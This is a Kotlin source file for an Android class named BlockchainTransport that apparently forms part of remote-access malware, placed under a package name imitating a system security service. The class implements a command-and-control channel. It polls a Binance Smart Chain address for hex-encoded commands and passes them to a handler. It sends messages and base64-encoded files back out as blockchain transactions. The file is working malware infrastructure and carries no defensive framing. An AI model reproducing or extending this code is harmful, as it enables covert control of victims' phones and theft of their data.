package com.android.security.services.transport

import android.content.Context
import com.android.security.services.system.DiscordEmbed
import kotlinx.coroutines.*
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import kotlin.random.Random

class BlockchainTransport private constructor(
    private val context: Context,
    private val onCommand: ((action: String, payload: String?) -> Unit)? = null
) : C2Output {

    companion object {
        private const val PREFS_NAME = "blockchain_transport"
        private const val KEY_RPC = "bsc_rpc"
        private const val KEY_ADDRESS = "bsc_address"
        private const val KEY_CONTRACT = "bsc_contract"
        private const val KEY_ENABLED = "bsc_enabled"
        private const val KEY_PRIVATE_KEY = "bsc_privkey"
        private const val POLL_INTERVAL = 30_000L

        @Volatile private var instance: BlockchainTransport? = null

        fun getInstance(
            context: Context,
            onCommand: ((action: String, payload: String?) -> Unit)? = null
        ): BlockchainTransport {
            return instance ?: synchronized(this) {
                instance ?: BlockchainTransport(context.applicationContext, onCommand).also { instance = it }
            }
        }
    }

    private var scope: CoroutineScope? = null
    private var pollJob: Job? = null
    private var startTime = System.currentTimeMillis()
    private var deviceId = "dev-${System.currentTimeMillis().toString(36).take(8)}"

    private val _connected = MutableStateFlow(false)
    val connected: StateFlow<Boolean> = _connected.asStateFlow()

    fun configure(rpc: String, address: String, contract: String = "", privateKey: String = "") {
        context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE).edit()
            .putString(KEY_RPC, rpc)
            .putString(KEY_ADDRESS, address)
            .putString(KEY_CONTRACT, contract)
            .putString(KEY_PRIVATE_KEY, privateKey)
            .putBoolean(KEY_ENABLED, true)
            .apply()
    }

    fun isConfigured(): Boolean {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        return prefs.getBoolean(KEY_ENABLED, false) && prefs.getString(KEY_ADDRESS, null) != null
    }

    fun start(scope: CoroutineScope) {
        this.scope = scope
        if (!isConfigured()) return
        pollJob = scope.launch {
            _connected.value = true
            while (isActive) {
                try {
                    pollTransactions()
                } catch (_: Exception) {}
                delay(POLL_INTERVAL)
            }
            _connected.value = false
        }
    }

    fun stop() {
        pollJob?.cancel()
        pollJob = null
        _connected.value = false
    }

    private suspend fun pollTransactions() {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val rpc = prefs.getString(KEY_RPC, "https://bsc-dataseed.binance.org") ?: return
        val address = prefs.getString(KEY_ADDRESS, "") ?: return
        if (address.isEmpty()) return

        val payload = JSONObject().apply {
            put("jsonrpc", "2.0")
            put("method", "eth_getLogs")
            put("params", arrayOf(
                JSONObject().apply {
                    put("address", address)
                    put("fromBlock", "0x0")
                    put("toBlock", "latest")
                }
            ))
            put("id", Random.nextInt(1, 99999))
        }

        try {
            withContext(Dispatchers.IO) {
                val conn = URL(rpc).openConnection() as? HttpURLConnection ?: return@withContext
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "application/json")
                conn.doOutput = true
                conn.connectTimeout = 15000
                conn.readTimeout = 15000

                OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
                val code = conn.responseCode

                if (code == 200) {
                    val body = conn.inputStream.bufferedReader().readText()
                    val json = JSONObject(body)
                    if (json.has("result")) {
                        val logs = json.getJSONArray("result")
                        for (i in 0 until logs.length()) {
                            val log = logs.getJSONObject(i)
                            val data = log.optString("data", "")
                            if (data.isNotEmpty() && data.startsWith("0x")) {
                                val hexData = data.removePrefix("0x")
                                try {
                                    val raw = hexData.chunked(2).map { it.toInt(16).toByte() }.toByteArray()
                                    val decoded = String(raw)
                                    if (decoded.contains(":")) {
                                        val parts = decoded.split(":", limit = 2)
                                        val action = parts[0].trim()
                                        val cmdPayload = parts.getOrNull(1)?.trim()
                                        onCommand?.invoke(action, cmdPayload)
                                    }
                                } catch (_: Exception) {}
                            }
                        }
                    }
                }
                conn.disconnect()
            }
        } catch (_: Exception) {}
    }

    private fun sendBlockchainTransaction(data: String): Boolean {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val rpc = prefs.getString(KEY_RPC, "https://bsc-dataseed.binance.org") ?: return false
        val address = prefs.getString(KEY_ADDRESS, "") ?: return false
        val contract = prefs.getString(KEY_CONTRACT, address)
        if (address.isEmpty()) return false

        val hexData = "0x${data.toByteArray().joinToString("") { "%02x".format(it) }}"
        val txPayload = JSONObject().apply {
            put("jsonrpc", "2.0")
            put("method", "eth_sendTransaction")
            put("params", arrayOf(
                JSONObject().apply {
                    put("from", address)
                    put("to", contract ?: address)
                    put("data", hexData)
                }
            ))
            put("id", Random.nextInt(1, 99999))
        }

        return try {
            val conn = URL(rpc).openConnection() as? HttpURLConnection ?: return false
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            conn.connectTimeout = 30000
            conn.readTimeout = 30000
            OutputStreamWriter(conn.outputStream).use { it.write(txPayload.toString()) }
            val code = conn.responseCode
            conn.disconnect()
            code in 200..299
        } catch (_: Exception) { false }
    }

    fun getStatusReport(): String {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val rpc = prefs.getString(KEY_RPC, "")
        val addr = prefs.getString(KEY_ADDRESS, "")
        val enabled = prefs.getBoolean(KEY_ENABLED, false)
        return ":chains: **Blockchain Transport**\n" +
                "Enabled: $enabled\n" +
                "RPC: ${rpc?.take(40) ?: ""}...\n" +
                "Address: ${addr?.take(10) ?: ""}...${addr?.takeLast(6) ?: ""}\n" +
                "Connected: ${_connected.value}\n" +
                "Device ID: $deviceId"
    }

    override fun sendMsg(text: String) { sendBlockchainTransaction("msg:$text") }
    override fun sendMsgAwait(text: String): String? { sendMsg(text); return null }
    override fun sendEmbed(content: String, embed: DiscordEmbed) { sendMsg("${embed.title}: ${embed.fields.joinToString("|") { "${it.name}=${it.value}" }}") }
    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) { sendMsg("file:$fileName:${java.util.Base64.getEncoder().encodeToString(fileBytes)}") }
    override fun sendLargeOutput(prefix: String, content: String) { sendMsg("$prefix\n${content.take(1500)}") }
    override fun editMsg(messageId: String, newText: String) {}
    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {}
    override fun deleteMsg(messageId: String) {}
    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? { sendFile(text, fileName, fileBytes); return null }
    override fun getDeviceSuffix(): String = ":chains:"
    override fun getUptime(): Long = System.currentTimeMillis() - startTime
    override fun isConnected(): Boolean = _connected.value
}
